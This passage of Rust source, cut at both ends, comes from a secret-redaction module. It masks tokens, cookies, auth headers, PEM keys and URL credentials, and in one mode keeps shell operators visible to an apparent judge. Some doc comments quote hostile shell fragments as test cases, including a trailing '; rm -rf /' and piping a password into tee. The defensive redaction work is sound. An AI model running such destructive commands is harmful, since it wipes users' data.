    }
    let rlo_views = build_reversed_rlo_views(&text);
    if rlo_views.bounds_exceeded {
        return MASK.to_owned();
    }
    for rlo in &rlo_views.views {
        collect_token_spans(&rlo.text, &|s, e| rlo.orig_span(s, e), &mut spans);
    }

    if spans.is_empty() {
        return text.into_owned();
    }
    spans.sort_unstable();
    replace_sorted_spans(&text, spans, MASK)
}

fn replace_sorted_spans(text: &str, spans: Vec<(usize, usize)>, replacement: &str) -> String {
    let spans = crate::scan_view::union_byte_spans(text, spans);
    let mut out = String::with_capacity(text.len());
    let mut cursor = 0;
    for (start, end) in spans {
        out.push_str(&text[cursor..start]);
        out.push_str(replacement);
        cursor = end;
    }
    out.push_str(&text[cursor..]);
    out
}

/// Strip leading X14 backslash line-continuations (`\\\r?\n[ \t]*` or
/// JSON-escaped `\\\\(?:\\r)?\\n(?:[ \t]|\\t)*`) from a matched field value so
/// quote, path, shell-expression, and marker checks inspect the actual value.
fn strip_leading_bs_continuations(mut raw: &str) -> &str {
    loop {
        let bytes = raw.as_bytes();
        if bytes.first() != Some(&b'\\') {
            break;
        }
        if bytes.get(1) == Some(&b'\r') && bytes.get(2) == Some(&b'\n') {
            raw = raw[3..].trim_start_matches([' ', '\t']);
            continue;
        }
        if bytes.get(1) == Some(&b'\n') {
            raw = raw[2..].trim_start_matches([' ', '\t']);
            continue;
        }
        if bytes.get(1) == Some(&b'\\') && bytes.get(2) == Some(&b'\\') {
            let next = if bytes.get(3..6) == Some(b"r\\n") {
                Some(6)
            } else if bytes.get(3) == Some(&b'n') {
                Some(4)
            } else {
                None
            };
            if let Some(mut i) = next {
                while i < bytes.len() {
                    if matches!(bytes[i], b' ' | b'\t') {
                        i += 1;
                    } else if bytes[i] == b'\\' && bytes.get(i + 1) == Some(&b't') {
                        i += 2;
                    } else {
                        break;
                    }
                }
                raw = &raw[i..];
                continue;
            }
        }
        break;
    }
    raw
}

/// Unquote a single `"..."`, `'...'`, or JSON-escaped `\"...\"` literal and
/// report whether it was single-quoted. Concatenated quote tokens such as
/// `""SECRET""`, `''SECRET''`, or `""SECRET` are returned unsplit as
/// `("", value, "", false)` so callers never strip outer quotes off a
/// multi-segment concatenation or misclassify it as single-quoted/blank.
fn split_value_quotes(value: &str) -> (&str, &str, &str, bool) {
    if value.len() >= 4 && value.starts_with("\\\"") && value.ends_with("\\\"") {
        let inner = &value[2..value.len() - 2];
        if !inner.contains('"') {
            return ("\\\"", inner, "\\\"", false);
        }
    }
    for quote in ['"', '\''] {
        if value.len() >= 2 && value.starts_with(quote) && value.ends_with(quote) {
            let inner = &value[1..value.len() - 1];
            if !inner.contains(quote) {
                return (&value[..1], inner, &value[value.len() - 1..], quote == '\'');
            }
        }
    }
    ("", value, "", false)
}

fn is_cookie_name_byte(b: u8) -> bool {
    b.is_ascii_alphanumeric()
        || matches!(
            b,
            b'_' | b'.' | b'!' | b'#' | b'%' | b'*' | b'+' | b'^' | b'~' | b'-'
        )
}

fn cookie_bare_end(s: &str) -> usize {
    let bytes = s.as_bytes();
    let mut i = 0;
    while i < bytes.len() {
        let b = bytes[i];
        if b == b'\\' {
            match bytes.get(i + 1) {
                // Stop before JSON-escaped newline/tab/quote delimiters so Judge
                // surfaces never swallow adjacent commands or JSON structure.
                Some(b'n' | b'r' | b't' | b'"' | b'\'') => return i,
                Some(b'\\') => i += 2,
                _ => i += 1,
            }
            continue;
        }
        if matches!(b, b';' | b'|' | b'&' | b'<' | b'>' | b'"' | b'\'' | b')') {
            return i;
        }
        let ch = s[i..].chars().next().expect("valid char boundary");
        if ch.is_whitespace() {
            return i;
        }
        i += ch.len_utf8();
    }
    s.len()
}

/// Judge-surface per-pair cookie masking (`Operators::Keep`, BUG-014-07):
/// masks each `name=value` cookie pair (or a single opaque token) without
/// swallowing trailing shell commands (`; rm -rf /`, `| tee x`), `$VAR`
/// splices, URLs, or method calls (`.send()`).
fn mask_cookie_pairs_keep<'t>(text: &'t str) -> Cow<'t, str> {
    if !COOKIE_HEADER_PREFIX.is_match(text) {
        return Cow::Borrowed(text);
    }
    let bytes = text.as_bytes();
    let mut out = String::with_capacity(text.len());
    let mut cursor = 0usize;
    let mut quote_scan = QuoteScan::default();
    let mut changed = false;

    for m in COOKIE_HEADER_PREFIX.find_iter(text) {
        if m.start() < cursor {
            continue;
        }
        let mut pos = m.end();
        out.push_str(&text[cursor..pos]);
        cursor = pos;

        // Parse one or more cookie pairs separated by `;`, or a single bare
        // cookie token if no `name=value` pair starts here.
        let mut parsed_any_pair = false;
        loop {
            if pos >= text.len() || text[pos..].starts_with(MASK) {
                break;
            }
            // Check if a `name=` pair starts at `pos`.
            let mut name_end = pos;
            while name_end < bytes.len() && is_cookie_name_byte(bytes[name_end]) {
                name_end += 1;
            }
            if name_end > pos && bytes.get(name_end) == Some(&b'=') {
                parsed_any_pair = true;
                let val_start = name_end + 1;
                // Check if value starts with a quote that OPENS a quoted value
                // (not a quote that closes an enclosing shell/HTTP header string).
                let first_val = text[val_start..].chars().next();
                if let Some(q @ ('"' | '\'')) = first_val
                    && !quote_scan.closes(text, val_start, q)
                    && let Some(rel_close) = text[val_start + 1..].find([q, '\n', '\r'])
                    && text.as_bytes()[val_start + 1 + rel_close] == q as u8
                {
                    let val_end = val_start + 1 + rel_close + 1;
                    let inner = &text[val_start + 1..val_end - 1];
                    if crate::judge_mask::contains_shell_expression(inner, q == '\'') {
                        out.push_str(&text[pos..val_end]);
                    } else {
                        out.push_str(MASK);
                        changed = true;
                    }
                    pos = val_end;
                } else {
                    // Bare cookie value up to first stop character.
                    let rel_end = cookie_bare_end(&text[val_start..]);
                    let val_end = val_start + rel_end;
                    let val = &text[val_start..val_end];
                    if crate::judge_mask::contains_shell_expression(val, false) {
                        out.push_str(&text[pos..val_end]);
                    } else {
                        out.push_str(MASK);
                        changed = true;
                    }
                    pos = val_end;
                }
                cursor = pos;

                // Handle an adjacent shell splice right after an empty value at
                // a closing quote, e.g. `curl -H "Cookie: a="$A"; sid=fixture"`
                // (no spaces inside the splice, so JS/Python concatenation like
                // `"Cookie: sid=" + sid + "; csrf=fixture"` stops cleanly at `"`).
                if let Some(q @ ('"' | '\'')) = text[pos..].chars().next()
                    && quote_scan.closes(text, pos, q)
                    && let Some(next_q) = text[pos + 1..].find([q, '\n', '\r'])
                    && text.as_bytes()[pos + 1 + next_q] == q as u8
                    && !text[pos + 1..pos + 1 + next_q].contains(char::is_whitespace)
                {
                    let splice_end = pos + 1 + next_q + 1;
                    let after_splice = &text[splice_end..];
                    if after_splice.starts_with(';') {
                        out.push_str(&text[pos..splice_end]);
                        pos = splice_end;
                        cursor = pos;
                    }
                }

                // Continue to next pair ONLY if `;` is followed by another `name=`.
                if bytes.get(pos) == Some(&b';') {
                    let mut next = pos + 1;
                    while next < bytes.len() && matches!(bytes[next], b' ' | b'\t') {
                        next += 1;
                    }
                    let mut next_name_end = next;
                    while next_name_end < bytes.len() && is_cookie_name_byte(bytes[next_name_end]) {
                        next_name_end += 1;
                    }
                    if next_name_end > next && bytes.get(next_name_end) == Some(&b'=') {
                        out.push_str(&text[pos..next]);
                        pos = next;
                        cursor = pos;
                        continue;
                    }
                }
                break;
            }

            if parsed_any_pair {
                break;
            }
            // No `name=value` pair right after `Cookie: `; mask a single opaque
            // bare token (e.g. `Cookie: tok123`, `cookie: dGhpc2lzYWZpeHR1cmU=`)
            // without crossing whitespace, quotes, or shell operators.
            let rel_end = cookie_bare_end(&text[pos..]);
            let tok_end = pos + rel_end;
            let tok = &text[pos..tok_end];
            if !tok.is_empty()
                && !crate::secret_corpus::is_redaction_marker(tok)
                && !crate::judge_mask::contains_shell_expression(tok, false)
                && !crate::secret_corpus::looks_like_path_or_url(tok)
            {
                out.push_str(MASK);
                changed = true;
                pos = tok_end;
                cursor = pos;
            }
            break;
        }
    }

    if !changed {
        return Cow::Borrowed(text);
    }
    out.push_str(&text[cursor..]);
    Cow::Owned(out)
}

/// Vellum #15706, Wren #15705: a quoted value holding only whitespace is no
/// value. It is the gap between two strings (`grep "token=" "$file"`), and
/// masking it would join them.
fn blank_quoted(value: &str) -> bool {
    value.len() >= 2
        && (value.starts_with('"') && value.ends_with('"')
            || value.starts_with('\'') && value.ends_with('\''))
        && value[1..value.len() - 1].trim().is_empty()
}

pub fn redact_text(input: &str) -> String {
    redact_text_inner(input, Operators::Mask)
}

/// Whether a mask may take a shell operator with it.
#[derive(Clone, Copy, PartialEq, Eq)]
enum Operators {
    /// The conversation context and the audit: every match is masked.
    Mask,
    /// A file's contents or Judge conversation shown to the judge: shell
    /// operators, `$()`/backtick/`${}`/`$VAR` expressions, paths, and excluded
    /// names stay visible.
    Keep,
}

/// The shell operators a mask must never take from a file's contents shown to
/// the judge (Wren #15700, Vellum #15701): masking one could hide a redirect,
/// a pipe or a second command, as the judge's own call rule already holds.
pub const SHELL_OPERATORS: [char; 5] = ['<', '>', '|', ';', '&'];

/// Whether replacing `original` with `replacement` takes away a shell
/// operator. A `<redacted>` or typed `<redacted:...>` marker in either text is
/// not counted (its own `<` and `>`).
pub fn removes_operator(original: &str, replacement: &str) -> bool {
    let orig_clean = crate::secret_corpus::strip_redaction_markers(original);
    let rep_clean = crate::secret_corpus::strip_redaction_markers(replacement);
    SHELL_OPERATORS
        .iter()
        .any(|&operator| orig_clean.matches(operator).count() > rep_clean.matches(operator).count())
}

fn holds_operator(text: &str) -> bool {
    let clean = crate::secret_corpus::strip_redaction_markers(text);
    clean.contains(SHELL_OPERATORS)
}

/// Vellum #15752: on a file's contents shown to the judge, a value that holds
/// a shell operator keeps each operator in place, and each run between them
/// is masked. The value's outer quotes stay, the whitespace around a run
/// stays, and an empty or blank run stays as it is, so a value of operators
/// alone is left as it is. A mask already in the value stays whole. Stated
/// cost: the judge sees which operator characters a secret holds, in order;
/// never a length or a letter.
pub fn mask_segments(value: &str) -> String {
    let quote = value
        .chars()
        .next()
        .filter(|first| matches!(first, '"' | '\''));
    let (open, inner, close) = match quote {
        Some(quote) if value.len() >= 2 && value.ends_with(quote) => (
            &value[..1],
            &value[1..value.len() - 1],
            &value[value.len() - 1..],
        ),
        Some(_) => (&value[..1], &value[1..], ""),
        None => ("", value, ""),
    };
    let parts: Vec<&str> = inner.split(MASK).collect();
    let beside_mask = parts.len() > 1;
    let parts: Vec<String> = parts
        .into_iter()
        .map(|part| mask_runs(part, beside_mask))
        .collect();
    format!("{open}{}{close}", parts.join(MASK))
}

/// [`mask_segments`] on text with no mask in it. Every run that is not
/// blank is masked whole, its inner spaces with it (Wren #15754: no word
/// count, and no run judged again as a number or a word). In a value an
/// earlier rule already masked (`beside_mask`), a run of quotes, brackets,
/// parentheses and commas alone is the shape around that mask
/// (`["<redacted>|<redacted>"`) and stays, so a second pass changes nothing.
fn mask_runs(text: &str, beside_mask: bool) -> String {
    let mut out = String::with_capacity(text.len() + MASK.len());
    let mut from = 0;
    for (at, operator) in text
        .match_indices(SHELL_OPERATORS)
        .chain(std::iter::once((text.len(), "")))
    {
        let run = &text[from..at];
        let core = run.trim();
        if core.is_empty() || beside_mask && core.chars().all(|ch| "\"'[]{}(),".contains(ch)) {
            out.push_str(run);
        } else {
            let lead = run.len() - run.trim_start().len();
            out.push_str(&run[..lead]);
            out.push_str(MASK);
            out.push_str(&run[lead + core.len()..]);
        }
        out.push_str(operator);
        from = at + operator.len();
    }
    out
}

/// What a file's contents shown to the judge put in a secret value's place:
/// the mask, or for a value holding an operator, [`mask_segments`].
fn file_mask(value: &str) -> String {
    if holds_operator(value) {
        mask_segments(value)
    } else {
        MASK.to_owned()
    }
}

/// Wren #15754: a value starting at a quote that closes an enclosing string
/// (`echo "password=" | tee -a "$F"`, whose rule reads `" | tee -a "`) is
/// command text, not a value. Split, it would hide the command after the
/// operator, so it is left as it is, as the secret-named rule leaves it.
fn opens_at_closing_quote(scan: &mut QuoteScan, text: &str, at: usize, value: &str) -> bool {
    value
        .chars()
        .next()
        .filter(|quote| matches!(quote, '"' | '\''))
        .is_some_and(|quote| scan.closes(text, at, quote))
}

/// Whether an enclosing string is open, read forward once per pass (so the
/// pass stays linear): inside `"…"` or `'…'` on the current line, a
/// backslash escaping outside single quotes, an apostrophe inside a word
/// (`don't`) not a quote, and no quote in a comment (`#` outside a string at
/// the line's start or after a space: `# the users' keys`).
#[derive(Default)]
pub struct QuoteScan {
    at: usize,
    single: bool,
    double: bool,
    escaped: bool,
    comment: bool,
    previous: Option<char>,
}

impl QuoteScan {
    /// Read on to `to` and say whether `quote` there would close a string
    /// (Wren #15700, Vellum #15701: such a quote never opens a value).
    pub fn closes(&mut self, text: &str, to: usize, quote: char) -> bool {
        if to > self.at {
            for (offset, ch) in text[self.at..to].char_indices() {
                let at = self.at + offset;
                if ch == '\n' {
                    (self.single, self.double, self.escaped, self.comment) =
                        (false, false, false, false);
                } else if self.comment {
                } else if self.escaped {
                    self.escaped = false;
                } else if ch == '\\' && !self.single {
                    self.escaped = true;
                } else if ch == '#'
                    && !self.single
                    && !self.double
                    && matches!(self.previous, None | Some(' ' | '\t' | '\n'))
                {
                    self.comment = true;
                } else if ch == '"' && !self.single {
                    self.double = !self.double;
                } else if ch == '\'' && !self.double {
                    let in_word = self.previous.is_some_and(char::is_alphanumeric)
                        && text[at + 1..]
                            .chars()
                            .next()
                            .is_some_and(char::is_alphanumeric);
                    if self.single || !in_word {
                        self.single = !self.single;
                    }
                }
                self.previous = Some(ch);
            }
            self.at = to;
        }
        match quote {
            '"' => self.double,
            '\'' => self.single,
            _ => false,
        }
    }
}

/// Provably safe O(len) ASCII short-circuit: no built-in credential rule,
/// token rule (shortest is `mwf_` + 8 = 12 bytes), PEM block, password hash,
/// URL credential, auth scheme, CLI flag, assignment, or nested overlay can
/// match an ASCII string shorter than 12 bytes that contains no `:`, `=`, or
/// whitespace.
#[inline]
fn cannot_match_any_text_rule(input: &str) -> bool {
    input.is_empty()
        || (input.is_ascii()
            && input.len() < 12
            && !input
                .as_bytes()
                .iter()
                .any(|&b| matches!(b, b':' | b'=' | b' ' | b'\t' | b'\n' | b'\r' | b'%' | b'+')))
}

fn redact_text_inner(input: &str, operators: Operators) -> String {
    if cannot_match_any_text_rule(input) {
        return input.to_owned();
    }
    let built_in = RedactionContext::new(&[]);
    // Mask YAML block scalars BEFORE `mask_secret_containers_with_policy` so a
    // nested YAML block scalar under a sensitive parent key (e.g.
    // `secrets:\n  api_key: |\n    <tok>`) has its indented body masked before
    // container scanning can rewrite the `|` indicator (W14).
    let yaml_pre: Cow<'_, str> = if input.contains(':')
        && (input.contains('|') || input.contains('>'))
        && (input.contains(['\n', '\r']) || input.contains("\\n") || input.contains("\\r"))
    {
        let masked = mask_yaml_block_scalars(input, &built_in, operators);
        if masked == input {
            Cow::Borrowed(input)
        } else {
            Cow::Owned(masked)
        }
    } else {
        Cow::Borrowed(input)
    };
    // Only invoke the container masker when the input can syntactically hold a
    // bracketed list/map (`key: [...]`), YAML block (`key:\n  - ...`), or
    // comma-joined assignment (`KEY=a,b`) — avoids heap allocation and regex
    // scans on millions of short audit/telemetry strings.
    let needs_containers = yaml_pre.contains([':', '='])
        && (yaml_pre.contains(['[', '{', ','])
            || yaml_pre.contains(['\n', '\r'])
            || yaml_pre.contains("\\n")
            || yaml_pre.contains("\\r"));
    let text: Cow<'_, str> = if needs_containers {
        let container_policy = match operators {
            Operators::Mask => crate::secret_containers::UnclosedPolicy::ToEndOfText,
            Operators::Keep => crate::secret_containers::UnclosedPolicy::SingleLine,
        };
        Cow::Owned(
            crate::secret_containers::mask_secret_containers_with_policy(
                &yaml_pre,
                MASK,
                container_policy,
                |name| match operators {
                    Operators::Mask => is_sensitive_key(name, &built_in),
                    Operators::Keep => {
                        !crate::secret_corpus::is_excluded_judge_name(name)
                            && is_sensitive_key(name, &built_in)
                    }
                },
                |value| match operators {
                    Operators::Mask => Some(MASK.to_owned()),
                    Operators::Keep => {
                        if crate::judge_mask::contains_shell_expression(value, false)
                            || crate::secret_corpus::looks_like_path_or_url(value)
                        {
                            None
                        } else {
                            Some(file_mask(value))
                        }
                    }
                },
            ),
        )
    } else {
        yaml_pre
    };
    // Fast path when no content rule can match and no zero-width/combining/
    // variation-selector/filler/C1/bidi/fullwidth/NUL/backspace/ANSI/confusable obfuscation exists.
    let has_obf = has_obfuscation_chars(&text);
    let has_confusable = has_confusable_chars(&text);
    if !has_obf && !has_confusable && !FAST_CONTENT_PRECHECK.is_match(&text) {
        return text.into_owned();
    }

    // 1. Structural PEM private key blocks:
    //    1a. Comment-tolerating PEM blocks (X11: `#`, `//`, `Comment:`, `Version:`
    //        inside genuine PEM blocks; leaves prose/fake PEM untouched).
    //    1b. Canonical structural PEM masker (`private_key_block`).
    //    1c. Standalone `-----END ... PRIVATE KEY-----` / SSH2 END footers
    //        (plus any immediately preceding strict PEM base64 lines, X11).
    let text = mask_pem_blocks_with_comments(&text, operators);
    let text = crate::private_key_block::mask_private_key_blocks(
        &text,
        crate::private_key_block::PemMaskStyle::ZeroLeak,
    );
    let text = mask_standalone_pem_ends(&text);
    // 2. Canonical secret tokens & password hashes (with obfuscation normalization).
    let text = mask_canonical_tokens_and_hashes(&text);
    // 2b. Obfuscated headers/fields/PEM/cookies/URLs/queries with interleaved
    // ANSI CSI/OSC, C1 escapes, `\x08` backspace, `\0`, zero-width/combining/
    // VS/filler/bidi, fullwidth ASCII, or combined homoglyphs (#30182, R13-02,
    // R14-03, R16-01, R17-05, H12-10). Run BEFORE raw field rules so
    // `;`/whitespace/quotes inside ANSI sequences cannot split a secret value
    // and leave the tail unmasked.
    let text = if has_obf || has_confusable {
        mask_obfuscated_spans(&text, &built_in, operators)
    } else {
        text
    };
    // 3. Explicit Authorization header (`Authorization: Bearer <val>` / `Basic <val>`),
    //    resumable past `==` (FB-R2), masking secret-shaped comparisons (V4-H7),
    //    and absorbing HTTP obs-fold continuation lines under `Operators::Mask`.
    let text = mask_auth_headers_resumable(&text, operators);
    // 4. Standalone `Bearer`/`Basic` (and percent-/`+`-separated `Token%20`/`Token+`)
    //    scheme credentials (guarded against prose, paths, and non-folded headers).
    let text = SCHEME_RULE
        .replace_all(&text, |caps: &regex::Captures<'_>| {
            let (Some(prefix_m), Some(scheme_m), Some(val_m)) = (
                caps.get(1),
                caps.get(2).or_else(|| caps.get(3)),
                caps.get(4),
            ) else {
                return caps[0].to_owned();
            };
            let scheme = scheme_m.as_str();
            let value = val_m.as_str();
            if !is_valid_scheme_obs_fold(
                &text,
                scheme_m.start(),
                scheme_m.end(),
                prefix_m.end(),
                val_m.end(),
            ) {
                return caps[0].to_owned();
            }
            if !crate::secret_corpus::is_credential_like_scheme_value_for(scheme, value) {
                return caps[0].to_owned();
            }
            if operators == Operators::Keep
                && (crate::judge_mask::contains_shell_expression(value, false)
                    || crate::secret_corpus::is_scheme_regex_or_placeholder(value))
            {
                return caps[0].to_owned();
            }
            let masked = match operators {
                Operators::Mask => MASK.to_owned(),
                Operators::Keep => file_mask(value),
            };
            format!("{}{masked}", prefix_m.as_str())
        })
        .into_owned();
    // 4b. Multiline secret assignments (triple-quoted `"""`/`'''`/`\"\"\"`,
    // backtick strings, and heredocs `<<EOF`, NEW-H39-02). Run BEFORE
    // `quoted_fields` and `SECRET_FIELD_RULE` so `""` at the start of `"""`
    // never gets sliced off leaving the multiline secret verbatim.
    let text = mask_multiline_secret_assignments(&text, &built_in, operators);
    // 4c. Bracket-indexed and URL-encoded secret key chains (`auth[token]=VAL`,
    // `env['SECRET_KEY']=VAL`, `auth%5Btoken%5D=VAL`, `auth%5Bapi_key%5D%3DVAL`,
    // NEW-H39-01 / V2-H6).
    let text = mask_bracketed_secret_assignments(&text, &built_in, operators);
    // 4d. XML secret-named tags (`<api_key>VAL</api_key>`, H89-03).
    let text = mask_xml_secret_tags(&text, &built_in, operators);
    // 4e. Nested JSON k/v objects (`{"k":"api_key","v":"..."}`,
    // `[{"name":"password","value":"..."}]`, X15).
    let text = mask_kv_pair_objects(&text, &built_in, operators);
    // A field under a quoted name, at any depth of JSON escaping (R3-names,
    // Sieve #27158), by the one predicate every path uses.
    let text = match quoted_fields::mask_quoted_fields(&text, &built_in, operators) {
        Cow::Owned(masked) => masked,
        Cow::Borrowed(_) => text,
    };
    // 5. Built-in secret-named assignments (`password=...`, `token: ...`, etc.).
    // On Judge surfaces (`Operators::Keep`), mask comma-joined runs under
    // built-in secret names BEFORE `SECRET_FIELD_RULE_KEEP` stops at `,`
    // (mirroring `judge_mask.rs`, so `token = a,b` never leaks `,b` while
    // `fn(token=val, y=1)` preserves `, y=1)`).
    let text = if operators == Operators::Keep && text.contains(',') && text.contains('=') {
        crate::secret_containers::mask_comma_runs(
            &text,
            &|name| {
                !crate::secret_corpus::is_excluded_judge_name(name)
                    && crate::secret_corpus::is_built_in_sensitive_key(name)
            },
            &|value| {
                if crate::judge_mask::contains_shell_expression(value, false)
                    || crate::secret_corpus::looks_like_path_or_url(value)
                {
                    None
                } else {
                    Some(file_mask(value))
                }
            },
        )
    } else {
        text
    };
    let text = mask_secret_fields_resumable(&text, operators);
    // 5a. Line-start `sig=<token>` / `signature=<token>` (V2-H4).
    let text = mask_line_start_signatures(&text, operators);
    // 5b. Homoglyph-obfuscated secret field names (`pаssword=`, `tоken=`, R2-2).
    let text = if has_confusable {
        mask_homoglyph_secret_fields(&text, &built_in, operators)
    } else {
        text
    };
    // 5c. YAML block scalars (`api_key: |\n  ...` and `>`, R2-1 / V2-H5).
    let text = mask_yaml_block_scalars(&text, &built_in, operators);
    // 6. Built-in secret-named CLI flags (`--password ...`, `--token ...`).
    let text = {
        let mut scan = QuoteScan::default();
        SECRET_FLAG_RULE
            .replace_all(&text, |caps: &regex::Captures<'_>| {
                let prefix = &caps[1];
                let val_m = caps.get(2).expect("group 2");
                let raw_val = val_m.as_str();
                let trailing = &text[val_m.end()..];
                let core_val = strip_leading_bs_continuations(raw_val);
                let (open, inner, _, single_quoted) = split_value_quotes(core_val);
                if crate::secret_corpus::is_redaction_marker(inner) {
                    return caps[0].to_owned();
                }
                match operators {
                    Operators::Mask => format!("{prefix}{MASK}"),
                    Operators::Keep => {
                        if blank_quoted(core_val)
                            || crate::secret_corpus::looks_like_path_or_url(inner)
                            || crate::judge_mask::contains_shell_expression(inner, single_quoted)
                            || crate::secret_corpus::is_judge_regex_value_fragment(
                                inner,
                                !open.is_empty(),
                                trailing,
                            )
                        {
                            return caps[0].to_owned();
                        }
                        let whole_start = caps.get(0).map_or(0, |m| m.start());
                        let value_at =
                            whole_start + prefix.len() + (raw_val.len() - core_val.len());
                        if holds_operator(core_val) {
                            if opens_at_closing_quote(&mut scan, &text, value_at, core_val) {
                                return caps[0].to_owned();
                            }
                            format!("{prefix}{}", mask_segments(core_val))
                        } else {
                            format!("{prefix}{MASK}")
                        }
                    }
                }
            })
            .into_owned()
    };
    // 7. Generic URL userinfo credentials up to the LAST `@` before host boundary.
    let text = URL_CREDENTIALS_RULE
        .replace_all(&text, |caps: &regex::Captures<'_>| {
            let esc = &caps[1];
            let scheme = &caps[2];
            let userinfo = &caps[3];
            let at = &caps[4];
            if crate::secret_corpus::is_redaction_marker(userinfo) {
                return caps[0].to_owned();
            }
            match operators {
                Operators::Mask => format!("{esc}{scheme}{MASK}{at}"),
                Operators::Keep => {
                    if crate::judge_mask::contains_shell_expression(userinfo, false) {
                        caps[0].to_owned()
                    } else {
                        format!("{esc}{scheme}{}{at}", file_mask(userinfo))
                    }
                }
            }
        })
        .into_owned();
    // 7b. Backslash / mixed-slash special-scheme and protocol-relative URL userinfo (R12-B-3).
    let text = BACKSLASH_URL_CREDENTIALS_RULE
        .replace_all(&text, |caps: &regex::Captures<'_>| {
            let prefix = &caps[1];
            let userinfo = &caps[2];
            let at = &caps[3];
            if crate::secret_corpus::is_redaction_marker(userinfo) {
                return caps[0].to_owned();
            }
            match operators {
                Operators::Mask => format!("{prefix}{MASK}{at}"),
                Operators::Keep => {
                    if crate::judge_mask::contains_shell_expression(userinfo, false) {
                        caps[0].to_owned()
                    } else {
                        format!("{prefix}{}{at}", file_mask(userinfo))
                    }
                }
            }
        })
        .into_owned();
    let text = PROTOCOL_RELATIVE_URL_CREDENTIALS_RULE
        .replace_all(&text, |caps: &regex::Captures<'_>| {
            let lead = &caps[1];
            let slashes = &caps[2];
            let userinfo = &caps[3];
            let tail = &caps[4];
            if crate::secret_corpus::is_redaction_marker(userinfo) {
                return caps[0].to_owned();
            }
            match operators {
                Operators::Mask => format!("{lead}{slashes}{MASK}{tail}"),
                Operators::Keep => {
                    if crate::judge_mask::contains_shell_expression(userinfo, false) {
                        caps[0].to_owned()
                    } else {
                        format!("{lead}{slashes}{}{tail}", file_mask(userinfo))
                    }
                }
            }
        })
        .into_owned();
    // 8. Secret-named query parameters (skipping short numeric `?code=200`).
    let text = QUERY_SECRET_RULE
        .replace_all(&text, |caps: &regex::Captures<'_>| {
            let prefix = &caps[1];
            let param_name = &caps[2];
            let val_m = caps.get(3).expect("group 3");
            let val = val_m.as_str();
            let trailing = &text[val_m.end()..];
            if crate::secret_corpus::is_redaction_marker(val) {
                return caps[0].to_owned();
            }
            // Guard against `?code=200` / `?code=404` / `?code=ok` false positives (BUG-014-09).
            if param_name.eq_ignore_ascii_case("code")
                && (val.len() < 4 || (val.len() <= 5 && val.bytes().all(|b| b.is_ascii_digit())))
            {
                return caps[0].to_owned();
            }
            if operators == Operators::Keep
                && (param_name.contains(['(', ')', '|', '\\', '*'])
                    || crate::judge_mask::contains_shell_expression(val, false)
                    || crate::secret_corpus::is_judge_regex_value_fragment(val, false, trailing))
            {
                return caps[0].to_owned();
            }
            let masked = match operators {
                Operators::Mask => MASK.to_owned(),
                Operators::Keep => file_mask(val),
            };
            format!("{prefix}{masked}")
        })
        .into_owned();
    // 9. Cookie headers: whole line (+ HTTP obs-fold continuations) on
    //    Zero-Leak sinks; per-pair on Judge surfaces.
    match operators {
        Operators::Mask => mask_cookie_lines_with_folds(&text),
        Operators::Keep => mask_cookie_pairs_keep(&text).into_owned(),
    }
}

#[inline]
fn advance_pos_boundary(text: &str, pos: usize, target: usize) -> usize {
    text.ceil_char_boundary(target.max(pos.saturating_add(1)).min(text.len()))
}

/// Detect whether `line` starts a new HTTP/YAML header (`Header-Name: ...`).
fn line_starts_new_header_name(trimmed: &str) -> bool {
    let Some((name, _)) = trimmed.split_once(':') else {
        return false;
    };
    let name = name.trim_end_matches([' ', '\t']);
    !name.is_empty()
        && name.len() <= 64
        && name.as_bytes().first().is_some_and(u8::is_ascii_alphabetic)
        && name
            .bytes()
            .all(|b| b.is_ascii_alphanumeric() || matches!(b, b'-' | b'_' | b'.'))
}

/// Compute the horizontal leading indentation (counting `' '`, `'\t'`, and
/// JSON-escaped `\t` after an escaped newline) of the logical line containing
/// `match_start`.
fn logical_line_indent_at(text: &str, match_start: usize) -> usize {
    let bytes = text.as_bytes();
    let mut line_start = match_start;
    let mut escaped_break = false;
    while line_start > 0 && !matches!(bytes[line_start - 1], b'\n' | b'\r') {
        if line_start >= 2
            && bytes[line_start - 2] == b'\\'
            && matches!(bytes[line_start - 1], b'n' | b'r')
        {
            let mut bs = 0usize;
            let mut k = line_start - 2;
            while bytes[k] == b'\\' {
                bs += 1;
                if k == 0 {
                    break;
                }
                k -= 1;
            }
            if !bs.is_multiple_of(2) {
                escaped_break = true;
                break;
            }
        }
        line_start -= 1;
    }
    let mut indent = 0usize;
    let mut i = line_start;
    while i < match_start {
        if matches!(bytes[i], b' ' | b'\t') {
            indent += 1;
            i += 1;
        } else if escaped_break && bytes[i] == b'\\' && bytes.get(i + 1) == Some(&b't') {
            indent += 1;
            i += 2;
        } else {
            break;
        }
    }
    indent
}

/// Count leading horizontal indentation (`' '`, `'\t'`, and JSON-escaped `\t`
/// when `escaped_nl` is true) starting at `start`, returning
/// `(indent_count, first_non_ws_index)`.
fn count_continuation_indent(bytes: &[u8], start: usize, escaped_nl: bool) -> (usize, usize) {
    let mut i = start;
    let mut indent = 0usize;
    while i < bytes.len() {
        if matches!(bytes[i], b' ' | b'\t') {
            indent += 1;
            i += 1;
        } else if escaped_nl && bytes[i] == b'\\' && bytes.get(i + 1) == Some(&b't') {
            indent += 1;
            i += 2;
        } else {
            break;
        }
    }
    (indent, i)
}

/// Validate RFC 7230 obs-fold newlines inside `text[val_start..val_end]`: if a
/// folded line does not indent strictly deeper than `match_start`'s logical
/// line or begins a new `Header-Name:` header, truncate right before that line
/// break (stripping trailing horizontal whitespace on the preceding line).
fn trim_invalid_auth_obs_fold(
    text: &str,
    match_start: usize,
    val_start: usize,
    val_end: usize,
) -> usize {
    let bytes = text.as_bytes();
    let header_indent = logical_line_indent_at(text, match_start);
    let mut i = val_start;
    let mut bs = 0usize;
    while i < val_end {
        let (nl_end, escaped_nl) = if bytes[i] == b'\r' && bytes.get(i + 1) == Some(&b'\n') {
            (i + 2, false)
        } else if matches!(bytes[i], b'\r' | b'\n') {
            (i + 1, false)
        } else if bytes[i] == b'\\' {
            if bs.is_multiple_of(2) {
                if bytes.get(i + 1..i + 4) == Some(b"r\\n") {
                    (i + 4, true)
                } else if matches!(bytes.get(i + 1), Some(b'n' | b'r')) {
                    (i + 2, true)
                } else {
                    bs += 1;
                    i += 1;
                    continue;
                }
            } else {
                bs += 1;
                i += 1;
                continue;
            }
        } else {
            bs = 0;
            i += 1;
            continue;
        };
        let (cont_indent, content_start) = count_continuation_indent(bytes, nl_end, escaped_nl);
        let mut line_end = content_start;
        let mut lbs = 0usize;
        while line_end < bytes.len() {
            let b = bytes[line_end];
            if matches!(b, b'\r' | b'\n') {
                break;
            }
            if escaped_nl && b == b'"' && lbs.is_multiple_of(2) {
                break;
            }
            if b == b'\\' {
                if lbs.is_multiple_of(2)
